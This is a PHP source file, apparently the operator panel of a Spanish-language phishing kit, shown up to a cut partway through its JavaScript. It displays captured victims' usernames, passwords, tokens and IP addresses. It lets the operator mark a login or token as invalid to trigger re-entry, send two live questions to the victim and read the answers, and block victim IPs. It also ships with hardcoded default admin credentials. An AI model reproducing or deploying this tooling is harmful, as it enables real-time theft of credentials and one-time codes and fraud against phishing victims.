<?php
session_start();

$usuario_admin = getenv('ADMIN_USER') ?: "admi";
$clave_admin   = getenv('ADMIN_PASS') ?: "lidersupremo";

$timeout = 7200;
if (isset($_SESSION['autenticado']) && isset($_SESSION['ultimo_acceso'])) {
    if (time() - $_SESSION['ultimo_acceso'] > $timeout) {
        unset($_SESSION['autenticado']);
        unset($_SESSION['ultimo_acceso']);
    }
}
if (isset($_SESSION['autenticado'])) {
    $_SESSION['ultimo_acceso'] = time();
}

$ruta_datos         = "/tmp/datos.txt";
$ruta_estado_token  = "/tmp/estado_token.txt";
$ruta_estado_login  = "/tmp/estado_login.txt";
$archivo_bloqueados = "/tmp/ips_bloqueadas.txt";
$ruta_pregunta1     = "/tmp/pregunta1.txt";
$ruta_pregunta2     = "/tmp/pregunta2.txt";
$ruta_respuesta1    = "/tmp/respuesta1.txt";
$ruta_respuesta2    = "/tmp/respuesta2.txt";

foreach ([$ruta_datos, $ruta_estado_token, $ruta_estado_login, $archivo_bloqueados, $ruta_pregunta1, $ruta_pregunta2, $ruta_respuesta1, $ruta_respuesta2] as $ruta) {
    if (!file_exists($ruta)) { @file_put_contents($ruta, ""); }
}

$ips_bloqueadas = [];
if (file_exists($archivo_bloqueados)) {
    $ips_bloqueadas = file($archivo_bloqueados, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
}

if (isset($_GET['accion']) && isset($_SESSION['autenticado'])) {
    $accion = $_GET['accion'];
    if ($accion === 'token_invalido') { @file_put_contents($ruta_estado_token, "invalido"); } 
    elseif ($accion === 'login_invalido') { @file_put_contents($ruta_estado_login, "invalido"); } 
    elseif ($accion === 'borrar_todo') {
        @file_put_contents($ruta_datos, "");
        @file_put_contents($ruta_estado_token, "");
        @file_put_contents($ruta_estado_login, "");
        @file_put_contents($ruta_pregunta1, "");
        @file_put_contents($ruta_pregunta2, "");
        @file_put_contents($ruta_respuesta1, "");
        @file_put_contents($ruta_respuesta2, "");
    } 
    elseif ($accion === 'bloquear_ip' && isset($_GET['ip'])) {
        $ip_a_bloquear = trim($_GET['ip']);
        if (!in_array($ip_a_bloquear, $ips_bloqueadas)) {
            $ips_bloqueadas[] = $ip_a_bloquear;
            @file_put_contents($archivo_bloqueados, implode(PHP_EOL, $ips_bloqueadas) . PHP_EOL, LOCK_EX);
        }
    } 
    elseif ($accion === 'desbloquear_ip' && isset($_GET['ip'])) {
        $ip_a_liberar = trim($_GET['ip']);
        $ips_bloqueadas = array_filter($ips_bloqueadas, function($i) use ($ip_a_liberar) { return trim($i) !== $ip_a_liberar; });
        @file_put_contents($archivo_bloqueados, implode(PHP_EOL, $ips_bloqueadas) . PHP_EOL, LOCK_EX);
    }
    header("Location: panel.php");
    exit();
}

if (isset($_POST['login_user'])) {
    if ($_POST['login_user'] === $usuario_admin && $_POST['login_pass'] === $clave_admin) {
        $_SESSION['autenticado'] = true;
        $_SESSION['ultimo_acceso'] = time();
        $_SESSION['reproducir_audio_admin'] = true; 
    } else {
        $error = "ACCESO DENEGADO";
    }
}

if (isset($_GET['logout'])) {
    unset($_SESSION['autenticado']);
    unset($_SESSION['ultimo_acceso']);
    header("Location: panel.php");
    exit();
}

// --- ENDPOINT AJAX PARA DATOS ---
if (isset($_GET['ajax_datos']) && isset($_SESSION['autenticado'])) {
    header('Content-Type: application/json; charset=utf-8');
    header('Cache-Control: no-cache, no-store, must-revalidate, max-age=0');
    header('Pragma: no-cache');
    header('Expires: 0');
    $lineas = [];
    if (file_exists($ruta_datos)) {
        $lineas = (array)@file($ruta_datos, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    }
    
    // Leer respuestas del cliente
    $respuestas1 = file_exists($ruta_respuesta1) ? trim(@file_get_contents($ruta_respuesta1)) : '';
    $respuestas2 = file_exists($ruta_respuesta2) ? trim(@file_get_contents($ruta_respuesta2)) : '';
    
    echo json_encode([
        'total' => count($lineas),
        'lineas' => array_values($lineas),
        'bloqueados' => array_values($ips_bloqueadas),
        'respuestas1' => $respuestas1,
        'respuestas2' => $respuestas2
    ]);
    exit();
}

// --- ENDPOINT AJAX PARA GUARDAR LAS 2 PREGUNTAS AL CLIENTE ---
if (isset($_GET['ajax_pregunta']) && isset($_SESSION['autenticado'])) {
    $num = isset($_GET['num']) ? intval($_GET['num']) : 0;
    $texto = isset($_GET['texto']) ? trim($_GET['texto']) : '';
    header('Content-Type: text/plain');
    
    if ($num === 1) {
        @file_put_contents($ruta_pregunta1, $texto, LOCK_EX);
        echo 'OK';
    } elseif ($num === 2) {
        @file_put_contents($ruta_pregunta2, $texto, LOCK_EX);
        echo 'OK';
    } else {
        echo 'ERROR';
    }
    exit();
}

// --- ENDPOINT AJAX PARA LIMPIAR RESPUESTAS ---
if (isset($_GET['ajax_limpiar_respuestas']) && isset($_SESSION['autenticado'])) {
    @file_put_contents($ruta_respuesta1, "");
    @file_put_contents($ruta_respuesta2, "");
    header('Content-Type: text/plain');
    echo 'OK';
    exit();
}

if (!isset($_SESSION['autenticado'])):
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>ACCESO RESTRINGIDO - SISTEMA 3100</title>
<link href="https://fonts.googleapis.com/css2?family=Orbitron:wght@400;700;900&family=Share+Tech+Mono&display=swap" rel="stylesheet">
<style>
    * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Share Tech Mono', 'Courier New', monospace; }
    
    body { 
        background-color: #050000;
        background-image: url('assets/img/dragon.jpeg');
        background-size: cover;
        background-position: center;
        background-attachment: fixed;
        background-repeat: no-repeat;
        display: flex;
        justify-content: center;
        align-items: center;
        height: 100vh;
        position: relative;
        overflow: hidden;
    }
    
    body::before {
        content: '';
        position: absolute;
        inset: 0;
        background: rgba(5, 0, 0, 0.35);
        z-index: 1;
    }
    
    body::after {
        content: '';
        position: absolute;
        inset: 0;
        background: repeating-linear-gradient(0deg, transparent, transparent 2px, rgba(255, 0, 51, 0.05) 2px, rgba(255, 0, 51, 0.05) 4px);
        z-index: 2;
        pointer-events: none;
    }
    
    .login-box {
        position: relative;
        z-index: 10;
        background: rgba(10, 0, 5, 0.75);
        padding: 50px 40px;
        border-radius: 4px;
        width: 400px;
        text-align: center;
        border: 1px solid rgba(255, 0, 51, 0.7);
        box-shadow: 0 0 40px rgba(255, 0, 51, 0.6), inset 0 0 40px rgba(255, 0, 51, 0.1);
        backdrop-filter: blur(6px);
        clip-path: polygon(0 15px, 15px 0, calc(100% - 15px) 0, 100% 15px, 100% calc(100% - 15px), calc(100% - 15px) 100%, 15px 100%, 0 calc(100% - 15px));
    }
    
    .login-box::before {
        content: '◢ SYSTEM ACCESS ◣';
        position: absolute;
        top: -12px;
        left: 50%;
        transform: translateX(-50%);
        background: #050000;
        color: #ff0033;
        font-family: 'Orbitron', sans-serif;
        font-size: 11px;
        font-weight: 700;
        letter-spacing: 3px;
        padding: 0 12px;
        text-shadow: 0 0 10px #ff0033;
    }
    
    .login-box h3 { 
        color: #ff0033;
        margin-bottom: 30px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 900;
        font-size: 20px;
        letter-spacing: 4px;
        text-shadow: 0 0 15px rgba(255, 0, 51, 0.9), 0 0 30px rgba(255, 0, 51, 0.5);
    }
    
    .login-box input { 
        width: 100%;
        padding: 15px;
        margin: 12px 0;
        background: rgba(255, 0, 51, 0.05);
        border: 1px solid rgba(255, 0, 51, 0.5);
        border-radius: 2px;
        color: #ffcccc;
        font-size: 14px;
        outline: none;
        font-family: 'Share Tech Mono', monospace;
        letter-spacing: 1px;
        transition: all 0.3s;
    }
    
    .login-box input::placeholder { color: #663333; letter-spacing: 2px; }
    
    .login-box input:focus {
        border-color: #ff0033;
        box-shadow: 0 0 20px rgba(255, 0, 51, 0.7), inset 0 0 20px rgba(255, 0, 51, 0.15);
        background: rgba(255, 0, 51, 0.1);
    }
    
    .login-box button { 
        width: 100%;
        padding: 15px;
        margin-top: 15px;
        background: linear-gradient(135deg, #ff0033, #cc0022);
        color: #fff;
        border: none;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        cursor: pointer;
        font-size: 14px;
        letter-spacing: 4px;
        transition: all 0.3s;
        box-shadow: 0 0 20px rgba(255, 0, 51, 0.8);
        clip-path: polygon(8px 0, 100% 0, 100% calc(100% - 8px), calc(100% - 8px) 100%, 0 100%, 0 8px);
    }
    
    .login-box button:hover { 
        background: linear-gradient(135deg, #ff1a4d, #ff0033);
        box-shadow: 0 0 40px rgba(255, 0, 51, 1);
        transform: translateY(-2px);
    }
    
    .error { 
        color: #ff3366;
        font-size: 12px;
        margin-bottom: 15px;
        font-family: 'Orbitron', sans-serif;
        letter-spacing: 2px;
        animation: blink 1s infinite;
    }
    
    @keyframes blink {
        0%, 100% { opacity: 1; }
        50% { opacity: 0.3; }
    }
</style>
</head>
<body>
    <div class="login-box">
        <h3>ACCESS DENIED</h3>
        <?php if(isset($error)) echo "<p class='error'>⚠ $error ⚠</p>"; ?>
        <form method="POST">
            <input type="text" name="login_user" placeholder="USER_ID" required>
            <input type="password" name="login_pass" placeholder="ACCESS_KEY" required>
            <button type="submit">AUTHENTICATE</button>
        </form>
    </div>
</body>
</html>
<?php exit(); endif; ?>

<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>NEURAL COMMAND CENTER - 3100</title>
<link href="https://fonts.googleapis.com/css2?family=Orbitron:wght@400;700;900&family=Share+Tech+Mono&display=swap" rel="stylesheet">
<style>
    :root {
        --neon-red: #ff0033;
        --neon-red-dark: #cc0022;
        --neon-green: #00ff88;
        --panel-bg: rgba(15, 0, 5, 0.65);
        --panel-border: rgba(255, 0, 51, 0.5);
        --text-primary: #ffcccc;
        --text-secondary: #ff6666;
        --text-dim: #aa4444;
    }
    
    * { box-sizing: border-box; font-family: 'Share Tech Mono', 'Courier New', monospace; }
    
    body {
        margin: 0;
        padding: 20px;
        min-height: 100vh;
        background-color: #050000;
        background-image: url('assets/img/dragon.jpeg');
        background-size: cover;
        background-position: center;
        background-attachment: fixed;
        background-repeat: no-repeat;
        position: relative;
        color: var(--text-primary);
    }
    
    body::before {
        content: '';
        position: fixed;
        inset: 0;
        background: rgba(5, 0, 0, 0.35);
        pointer-events: none;
        z-index: 0;
    }
    
    body::after {
        content: '';
        position: fixed;
        inset: 0;
        background: repeating-linear-gradient(
            0deg,
            transparent,
            transparent 2px,
            rgba(255, 0, 51, 0.04) 2px,
            rgba(255, 0, 51, 0.04) 4px
        );
        pointer-events: none;
        z-index: 1;
    }
    
    .header { 
        position: relative;
        z-index: 2;
        display: flex;
        justify-content: space-between;
        align-items: center;
        background: var(--panel-bg);
        padding: 15px 22px;
        border-radius: 2px;
        border: 1px solid var(--panel-border);
        box-shadow: 0 0 25px rgba(255, 0, 51, 0.4), inset 0 0 30px rgba(255, 0, 51, 0.08);
        flex-wrap: wrap;
        gap: 10px;
        backdrop-filter: blur(6px);
        clip-path: polygon(0 10px, 10px 0, calc(100% - 10px) 0, 100% 10px, 100% calc(100% - 10px), calc(100% - 10px) 100%, 10px 100%, 0 calc(100% - 10px));
    }
    
    .header h2 { 
        font-family: 'Orbitron', sans-serif;
        font-size: 17px;
        margin: 0;
        color: var(--neon-red);
        font-weight: 900;
        letter-spacing: 4px;
        text-shadow: 0 0 10px var(--neon-red), 0 0 20px rgba(255, 0, 51, 0.6);
    }
    
    .mensaje-panel {
        position: relative;
        z-index: 2;
        margin-top: 15px;
        background: var(--panel-bg);
        border-radius: 2px;
        border: 1px solid var(--panel-border);
        box-shadow: 0 0 20px rgba(255, 0, 51, 0.35);
        backdrop-filter: blur(6px);
        padding: 12px 16px;
    }
    
    .mensaje-panel .row {
        display: flex;
        align-items: center;
        gap: 12px;
        flex-wrap: wrap;
        margin-bottom: 8px;
    }
    
    .mensaje-panel .row:last-child { margin-bottom: 0; }
    
    .mensaje-panel .label {
        font-family: 'Orbitron', sans-serif;
        font-size: 11px;
        font-weight: 700;
        color: var(--neon-red);
        letter-spacing: 2px;
        text-shadow: 0 0 8px rgba(255, 0, 51, 0.7);
        white-space: nowrap;
        min-width: 110px;
    }
    
    .mensaje-panel input {
        flex: 1;
        min-width: 250px;
        padding: 8px 12px;
        background: rgba(255, 0, 51, 0.08);
        border: 1px solid rgba(255, 0, 51, 0.4);
        border-radius: 2px;
        color: #ffcccc;
        font-family: 'Share Tech Mono', monospace;
        font-size: 12px;
        outline: none;
        transition: all 0.3s;
    }
    
    .mensaje-panel input:focus {
        border-color: var(--neon-red);
        box-shadow: 0 0 15px rgba(255, 0, 51, 0.5);
        background: rgba(255, 0, 51, 0.12);
    }
    
    .mensaje-panel input::placeholder { color: #663333; letter-spacing: 1px; }
    
    .btn-enviar {
        padding: 8px 16px;
        background: linear-gradient(135deg, #ff0033, #990022);
        color: #fff;
        border: 1px solid #ff0033;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 11px;
        letter-spacing: 2px;
        cursor: pointer;
        box-shadow: 0 0 15px rgba(255, 0, 51, 0.7);
        transition: all 0.3s;
    }
    .btn-enviar:hover { box-shadow: 0 0 30px rgba(255, 0, 51, 1); }
    
    .btn-limpiar {
        padding: 8px 16px;
        background: rgba(255, 0, 51, 0.15);
        color: var(--neon-red);
        border: 1px solid var(--neon-red);
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 11px;
        letter-spacing: 2px;
        cursor: pointer;
        transition: all 0.3s;
    }
    .btn-limpiar:hover { background: var(--neon-red); color: #fff; box-shadow: 0 0 20px rgba(255, 0, 51, 0.9); }
    
    .mensaje-estado {
        margin-top: 8px;
        font-size: 10px;
        color: var(--text-dim);
        font-family: 'Share Tech Mono', monospace;
        letter-spacing: 1px;
    }
    
    /* --- PANEL DE RESPUESTAS DEL CLIENTE --- */
    .respuestas-panel {
        position: relative;
        z-index: 2;
        margin-top: 15px;
        background: var(--panel-bg);
        border-radius: 2px;
        border: 1px solid rgba(0, 255, 136, 0.5);
        box-shadow: 0 0 20px rgba(0, 255, 136, 0.3);
        backdrop-filter: blur(6px);
        padding: 12px 16px;
    }
    
    .respuestas-panel .header-resp {
        display: flex;
        justify-content: space-between;
        align-items: center;
        margin-bottom: 10px;
    }
    
    .respuestas-panel .titulo {
        font-family: 'Orbitron', sans-serif;
        font-size: 12px;
        font-weight: 700;
        color: var(--neon-green);
        letter-spacing: 2px;
        text-shadow: 0 0 8px rgba(0, 255, 136, 0.7);
    }
    
    .respuestas-panel .btn-clear-resp {
        padding: 4px 10px;
        background: rgba(0, 255, 136, 0.15);
        color: var(--neon-green);
        border: 1px solid var(--neon-green);
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 9px;
        letter-spacing: 1px;
        cursor: pointer;
        transition: all 0.3s;
    }
    .respuestas-panel .btn-clear-resp:hover {
        background: var(--neon-green);
        color: #0a1a10;
    }
    
    .respuesta-item {
        margin-bottom: 8px;
    }
    
    .respuesta-item:last-child { margin-bottom: 0; }
    
    .respuesta-item .label-resp {
        font-family: 'Orbitron', sans-serif;
        font-size: 10px;
        font-weight: 700;
        color: var(--neon-green);
        letter-spacing: 2px;
        margin-bottom: 4px;
        display: block;
    }
    
    .respuesta-item .valor-resp {
        padding: 8px 12px;
        background: rgba(0, 255, 136, 0.08);
        border: 1px solid rgba(0, 255, 136, 0.4);
        border-radius: 2px;
        color: var(--neon-green);
        font-family: 'Share Tech Mono', monospace;
        font-size: 12px;
        min-height: 20px;
        word-break: break-word;
        text-shadow: 0 0 4px rgba(0, 255, 136, 0.4);
    }
    
    .respuesta-item .valor-resp.vacio {
        color: var(--text-dim);
        font-style: italic;
        text-shadow: none;
    }
    
    .ips-panel {
        position: relative;
        z-index: 2;
        margin-top: 15px;
        background: var(--panel-bg);
        border-radius: 2px;
        border: 1px solid var(--panel-border);
        box-shadow: 0 0 20px rgba(255, 0, 51, 0.35);
        overflow: hidden;
        backdrop-filter: blur(6px);
        max-width: 480px;
    }
    
    .ips-header {
        padding: 8px 14px;
        background: linear-gradient(135deg, rgba(255, 0, 51, 0.2), rgba(255, 0, 51, 0.08));
        border-bottom: 1px solid var(--panel-border);
        display: flex;
        justify-content: space-between;
        align-items: center;
    }
    
    .ips-header h3 { 
        margin: 0;
        font-family: 'Orbitron', sans-serif;
        font-size: 11px;
        font-weight: 700;
        color: var(--neon-red);
        letter-spacing: 2px;
        text-shadow: 0 0 8px rgba(255, 0, 51, 0.7);
    }
    
    .ips-body { 
        padding: 6px 10px;
        max-height: 120px;
        overflow-y: auto;
        font-size: 11px;
    }
    
    .ip-row {
        display: flex;
        justify-content: space-between;
        align-items: center;
        padding: 6px 8px;
        margin: 4px 0;
        border-radius: 2px;
        font-size: 11px;
        transition: all 0.2s;
    }
    
    .ip-row:hover { transform: translateX(2px); }
    
    .ip-address {
        font-family: 'Share Tech Mono', monospace;
        font-weight: 700;
        padding: 3px 9px;
        border-radius: 2px;
        font-size: 11px;
        letter-spacing: 0.5px;
    }
    
    .ip-count {
        color: #fff;
        padding: 2px 8px;
        border-radius: 10px;
        font-size: 9px;
        font-weight: 700;
        font-family: 'Orbitron', sans-serif;
    }
    
    .ip-bloqueada {
        background: #cc0000;
        color: #fff;
        padding: 1px 6px;
        border-radius: 2px;
        font-size: 9px;
        margin-left: 4px;
        font-weight: 700;
        font-family: 'Orbitron', sans-serif;
        letter-spacing: 1px;
        animation: pulse 1.5s infinite;
    }
    
    @keyframes pulse {
        0%, 100% { box-shadow: 0 0 5px #cc0000; }
        50% { box-shadow: 0 0 15px #ff0033, 0 0 25px #ff0033; }
    }
    
    .empty-state { text-align: center; color: var(--text-dim); padding: 8px; font-size: 10px; letter-spacing: 2px; }
    
    .table-container { 
        position: relative;
        z-index: 2;
        margin-top: 15px;
        background: var(--panel-bg);
        border-radius: 2px;
        border: 1px solid var(--panel-border);
        box-shadow: 0 0 20px rgba(255, 0, 51, 0.35);
        overflow-x: auto;
        backdrop-filter: blur(6px);
    }
    
    table { width: 100%; border-collapse: collapse; text-align: left; font-size: 13px; }
    
    th, td { padding: 10px 14px; border-bottom: 1px solid rgba(255, 0, 51, 0.15); color: var(--text-primary); }
    
    th { 
        background: linear-gradient(135deg, rgba(255, 0, 51, 0.3), rgba(255, 0, 51, 0.12));
        color: var(--neon-red);
        text-transform: uppercase;
        font-family: 'Orbitron', sans-serif;
        font-size: 10px;
        font-weight: 700;
        letter-spacing: 2px;
        text-shadow: 0 0 8px rgba(255, 0, 51, 0.8);
        border-bottom: 1px solid var(--neon-red);
    }
    
    tr:hover { background: rgba(255, 0, 51, 0.06); }
    
    .btn-accion { 
        background: var(--neon-red-dark);
        color: #fff;
        border: 1px solid var(--neon-red);
        padding: 6px 10px;
        border-radius: 2px;
        cursor: pointer;
        font-weight: 700;
        text-decoration: none;
        display: inline-block;
        font-size: 10px;
        margin: 2px;
        font-family: 'Orbitron', sans-serif;
        letter-spacing: 1px;
        text-transform: uppercase;
        transition: all 0.3s;
        box-shadow: 0 0 8px rgba(255, 0, 51, 0.4);
    }
    
    .btn-accion:hover { 
        background: var(--neon-red);
        box-shadow: 0 0 20px rgba(255, 0, 51, 0.9);
        transform: translateY(-1px);
    }
    
    .btn-user { background: rgba(255, 0, 51, 0.5); }
    .btn-block { background: #0a0000; border-color: var(--neon-red); }
    
    .btn-borrar { 
        background: linear-gradient(135deg, #ff0033, #990022);
        color: #fff;
        padding: 9px 16px;
        text-decoration: none;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 11px;
        letter-spacing: 2px;
        border: 1px solid var(--neon-red);
        box-shadow: 0 0 15px rgba(255, 0, 51, 0.7);
        transition: all 0.3s;
    }
    .btn-borrar:hover { box-shadow: 0 0 30px rgba(255, 0, 51, 1); }
    
    .logout { 
        background: rgba(255, 0, 51, 0.15);
        color: var(--neon-red);
        padding: 9px 16px;
        text-decoration: none;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 11px;
        letter-spacing: 2px;
        border: 1px solid var(--neon-red);
        transition: all 0.3s;
    }
    .logout:hover { background: var(--neon-red); color: #fff; box-shadow: 0 0 20px rgba(255, 0, 51, 0.9); }
    
    .badge-pend { 
        color: #ff3366;
        font-weight: 700;
        background: rgba(255, 0, 51, 0.15);
        padding: 3px 10px;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-size: 10px;
        letter-spacing: 1px;
        border: 1px solid rgba(255, 0, 51, 0.4);
        animation: pulse 2s infinite;
    }
    
    .badge-ok { 
        color: #00ff88;
        font-weight: 700;
        background: rgba(0, 255, 136, 0.1);
        padding: 3px 10px;
        border-radius: 2px;
        font-family: 'Orbitron', sans-serif;
        font-size: 10px;
        letter-spacing: 1px;
        border: 1px solid rgba(0, 255, 136, 0.4);
        box-shadow: 0 0 10px rgba(0, 255, 136, 0.3);
    }
    
    .test-btn { 
        padding: 9px 13px;
        color: #fff;
        border: 1px solid var(--panel-border);
        border-radius: 2px;
        cursor: pointer;
        margin-right: 5px;
        font-family: 'Orbitron', sans-serif;
        font-weight: 700;
        font-size: 11px;
        letter-spacing: 1px;
        background: rgba(255, 0, 51, 0.2);
        transition: all 0.3s;
    }
    .test-btn:hover { box-shadow: 0 0 20px rgba(255, 0, 51, 0.8); }
    
    #total-conectados {
        background: var(--neon-red);
        padding: 3px 10px;
        border-radius: 2px;
        font-size: 10px;
        font-weight: 700;
        font-family: 'Orbitron', sans-serif;
        letter-spacing: 2px;
        box-shadow: 0 0 15px rgba(255, 0, 51, 0.8);
    }
</style>
</head>
<body>

    <div class="header">
        <h2>⬢ NEURAL COMMAND CENTER ⬢</h2>
        <div>
            <button onclick="reproducirAudio('admin')" class="test-btn">TEST ADMIN</button>
            <button onclick="reproducirAudio('login')" class="test-btn">TEST USER</button>
            <button onclick="reproducirAudio('token')" class="test-btn">TEST TOKEN</button>
            <a href="panel.php?accion=borrar_todo" class="btn-borrar" onclick="return confirm('¿Borrar todos los registros?');">🗑️ PURGE ALL</a>
            <a href="panel.php?logout=true" class="logout" style="margin-left: 5px;">DISCONNECT</a>
        </div>
    </div>

    <!-- ============================================================
         PANEL DE 2 PREGUNTAS AL CLIENTE
         ============================================================ -->
    <div class="mensaje-panel">
        <div class="row">
            <span class="label">⬢ PREGUNTA 1:</span>
            <input 
                type="text" 
                id="pregunta1Admin" 
                placeholder="Escribe la primera pregunta para el cliente..." 
                maxlength="150">
            <button onclick="enviarPregunta(1)" class="btn-enviar">📡 ENVIAR</button>
            <button onclick="limpiarPregunta(1)" class="btn-limpiar">✖ LIMPIAR</button>
        </div>
        <div class="row">
            <span class="label">⬢ PREGUNTA 2:</span>
            <input 
                type="text" 
                id="pregunta2Admin" 
                placeholder="Escribe la segunda pregunta para el cliente..." 
                maxlength="150">
            <button onclick="enviarPregunta(2)" class="btn-enviar">📡 ENVIAR</button>
            <button onclick="limpiarPregunta(2)" class="btn-limpiar">✖ LIMPIAR</button>
        </div>
        <div class="mensaje-estado" id="mensajeEstado"></div>
    </div>

    <!-- ============================================================
         PANEL DE RESPUESTAS DEL CLIENTE (2 CASILLAS)
         ============================================================ -->
    <div class="respuestas-panel">
        <div class="header-resp">
            <span class="titulo">📥 RESPUESTAS DEL CLIENTE</span>
            <button class="btn-clear-resp" onclick="limpiarRespuestas()">🗑️ LIMPIAR RESPUESTAS</button>
        </div>
        <div class="respuesta-item">
            <span class="label-resp">⬢ RESPUESTA 1:</span>
            <div class="valor-resp vacio" id="respuesta1Display">// ESPERANDO RESPUESTA DEL CLIENTE //</div>
        </div>
        <div class="respuesta-item">
            <span class="label-resp">⬢ RESPUESTA 2:</span>
            <div class="valor-resp vacio" id="respuesta2Display">// ESPERANDO RESPUESTA DEL CLIENTE //</div>
        </div>
    </div>

    <div class="ips-panel">
        <div class="ips-header">
            <h3>⬢ IPs CONECTADAS</h3>
            <span id="total-conectados">0 ONLINE</span>
        </div>
        <div class="ips-body" id="ips-lista">
            <div class="empty-state">// ESPERANDO CONEXIONES //</div>
        </div>
    </div>

    <div class="table-container">
        <table>
            <thead>
                <tr>
                    <th>Timestamp</th>
                    <th>IP Address</th>
                    <th>Usuario</th>
                    <th>Clave</th>
                    <th>Token</th>
                    <th>Status</th>
                    <th>Actions</th>
                </tr>
            </thead>
            <tbody id="tabla-cuerpo">
                <tr><td colspan="7" style="text-align:center; padding: 20px; color: var(--text-dim); letter-spacing: 2px;">// INITIALIZING DATA STREAM //</td></tr>
            </tbody>
        </table>
    </div>

    <script>
        let audioActual = null;
        function reproducirAudio(tipo) {
            let archivo = "";
            if (tipo === 'admin') archivo = 'chavez_admin.mp3';
            else if (tipo === 'login') archivo = 'chavez_login.mp3';
            else if (tipo === 'token') archivo = 'chavez_token.mp3';
            if (!archivo) return;
            if (audioActual) { audioActual.pause(); audioActual.currentTime = 0; }
            audioActual = new Audio(archivo);
            audioActual.volume = 1.0;
            audioActual.play().catch(() => { console.log("Audio bloqueado por el navegador."); });
        }

        <?php if (isset($_SESSION['reproducir_audio_admin'])): unset($_SESSION['reproducir_audio_admin']); ?>
        window.addEventListener('DOMContentLoaded', () => { reproducirAudio('admin'); });
        <?php endif; ?>

        // ============================================
        // ENVÍO Y LIMPIEZA DE LAS 2 PREGUNTAS AL CLIENTE
        // ============================================
        function enviarPregunta(num) {
            const inputId = num === 1 ? 'pregunta1Admin' : 'pregunta2Admin';
            const input = document.getElementById(inputId);
            const estado = document.getElementById('mensajeEstado');
            const mensaje = input.value.trim();
            
            if (mensaje === '') {
                estado.textContent = '// ERROR: Pregunta ' + num + ' vacía';
                estado.style.color = '#ff3366';
                return;
            }
            
            fetch('panel.php?ajax_pregunta=1&num=' + num + '&texto=' + encodeURIComponent(mensaje), {
                method: 'GET',
                cache: 'no-store'
            })
            .then(res => res.text())
            .then(data => {
                if (data === 'OK') {
                    estado.textContent = '// ✓ PREGUNTA ' + num + ' ENVIADA AL CLIENTE';
                    estado.style.color = '#00ff88';
                    input.value = '';
                } else {
                    estado.textContent = '// ERROR AL ENVIAR';
                    estado.style.color = '#ff3366';
                }
            })
            .catch(() => {
                estado.textContent = '// ERROR DE CONEXIÓN';
                estado.style.color = '#ff3366';
            });
        }

        function limpiarPregunta(num) {
            const inputId = num === 1 ? 'pregunta1Admin' : 'pregunta2Admin';
            const estado = document.getElementById('mensajeEstado');
            
            fetch('panel.php?ajax_pregunta=1&num=' + num + '&texto=', {
                method: 'GET',
                cache: 'no-store'
            })
            .then(res => res.text())
            .then(data => {
                if (data === 'OK') {
                    estado.textContent = '// ✓ PREGUNTA ' + num + ' LIMPIADA';
                    estado.style.color = '#00ff88';
                    document.getElementById(inputId).value = '';
                }
            });
        }

        // ============================================
        // LIMPIAR RESPUESTAS DEL CLIENTE
        // ============================================
        function limpiarRespuestas() {
            if (!confirm('¿Limpiar las respuestas del cliente?')) return;

            fetch('panel.php?ajax_limpiar_respuestas=1', {
                method: 'GET',
                cache: 'no-store'
            })
            .then(res => res.text())
            .then(data => {
                if (data === 'OK') {
                    document.getElementById('respuesta1Display').textContent = '// ESPERANDO RESPUESTA DEL CLIENTE //';
                    document.getElementById('respuesta1Display').classList.add('vacio');
                    document.getElementById('respuesta2Display').textContent = '// ESPERANDO RESPUESTA DEL CLIENTE //';
                    document.getElementById('respuesta2Display').classList.add('vacio');
                }
            });
        }

        // ============================================
        // COLOR ÚNICO POR IP — Algoritmo GOLDEN RATIO
        // ============================================
        function colorForIP(ip) {
            let sum = 0;
            for (let i = 0; i < ip.length; i++) {
                sum += ip.charCodeAt(i) * (i + 1);
            }
            let hue = Math.round((sum * 137.508) % 360);
            
            return {
                bg:      `hsla(${hue}, 90%, 55%, 0.22)`,
                bgHover: `hsla(${hue}, 90%, 55%, 0.40)`,
                border:  `hsla(${hue}, 95%, 65%, 0.85)`,
                text:    `hsl(${hue}, 100%, 80%)`,
                glow:    `hsla(${hue}, 95%, 65%, 0.75)`
            };
        }

        let ultimoTotal = 0;
        let ultimosTokens = 0;
        let primeraCarga = true;

        function actualizarPanel() {
            fetch('panel.php?ajax_datos=1', {
                cache: 'no-store',
                headers: { 'Cache-Control': 'no-cache' }
            })
            .then(response => response.json())
            .then(data => {
                let lineas = data.lineas || [];
                let ips_bloqueadas = data.bloqueados || [];
                let tbody = document.getElementById('tabla-cuerpo');

                // ============================================
                // MOSTRAR RESPUESTAS DEL CLIENTE
                // ============================================
                const r1 = (data.respuestas1 || '').trim();
                const r2 = (data.respuestas2 || '').trim();

                const display1 = document.getElementById('respuesta1Display');
                const display2 = document.getElementById('respuesta2Display');

                if (r1) {
                    const lineas1 = r1.split('\n').filter(l => l.trim() !== '');
                    const ultima1 = lineas1.length > 0 ? lineas1[lineas1.length - 1] : '';
                    if (ultima1) {
                        display1.textContent = ultima1;
                        display1.classList.remove('vacio');
                    }
                }

                if (r2) {
                    const lineas2 = r2.split('\n').filter(l => l.trim() !== '');
                    const ultima2 = lineas2.length > 0 ? lineas2[lineas2.length - 1] : '';
                    if (ultima2) {
                        display2.textContent = ultima2;
                        display2.classList.remove('vacio');
                    }
                }

                // ============================================
                // RESTO DEL PANEL (IPs, tabla, etc.)
                // ============================================
                if (lineas.length === 0) {
                    tbody.innerHTML = '<tr><td colspan="7" style="text-align:center; padding: 20px; color: var(--text-dim); letter-spacing: 2px;">// NO DATA CAPTURED //</td></tr>';
                    document.getElementById('ips-lista').innerHTML = '<div class="empty-state">// ESPERANDO CONEXIONES //</div>';
                    document.getElementById('total-conectados').textContent = '0 ONLINE';
                    ultimoTotal = 0;
                    ultimosTokens = 0;
                    primeraCarga = false;
                    return;
                }

